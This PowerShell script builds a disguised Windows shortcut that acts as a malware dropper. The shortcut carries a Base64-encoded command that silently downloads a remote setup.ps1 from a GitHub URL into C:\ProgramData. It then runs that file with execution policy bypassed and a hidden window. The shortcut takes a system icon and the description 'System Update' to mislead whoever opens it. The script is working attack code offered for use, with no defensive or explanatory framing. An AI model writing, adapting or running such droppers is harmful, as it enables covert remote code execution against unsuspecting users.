# ==========================================
# CONFIGURATION
# ==========================================
$Ps1Url = "https://github.com/thomas39521/dagger/raw/main/setup.ps1" # CHANGE THIS TO YOUR URL
$LocalPs1Name = "setup.ps1"
$DestinationPath = "C:\ProgramData\$LocalPs1Name"

# ==========================================
# Build the Base64 command
# ==========================================
# This script downloads the payload and executes it with a hidden window
$EncodedCommand = @"
`$ErrorActionPreference = 'SilentlyContinue'
`$url = '$Ps1Url'
`$dest = '$DestinationPath'
Invoke-WebRequest -Uri `$url -OutFile `$dest -UseBasicParsing
Start-Process powershell.exe -ArgumentList '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"`$dest`"' -WindowStyle Hidden
"@

# Encode to Base64
$Bytes = [System.Text.Encoding]::Unicode.GetBytes($EncodedCommand)
$Base64 = [Convert]::ToBase64String($Bytes)

# ==========================================
# Create the .lnk file
# ==========================================
$ShortcutPath = "D:\JongUiSong Data\dagger\DaggerLauncher.lnk" # UPDATE THIS PATH
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($ShortcutPath)

$Shortcut.TargetPath = "powershell.exe"
$Shortcut.Arguments = "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand $Base64"
$Shortcut.WorkingDirectory = "D:\JongUiSong Data\dagger"
$Shortcut.IconLocation = "C:\Windows\System32\shell32.dll,13" 
$Shortcut.Description = "System Update"
$Shortcut.WindowStyle = 7 # 7 = Minimized/Hidden

$Shortcut.Save()

Write-Host "Hidden shortcut generated at: $ShortcutPath" -ForegroundColor Green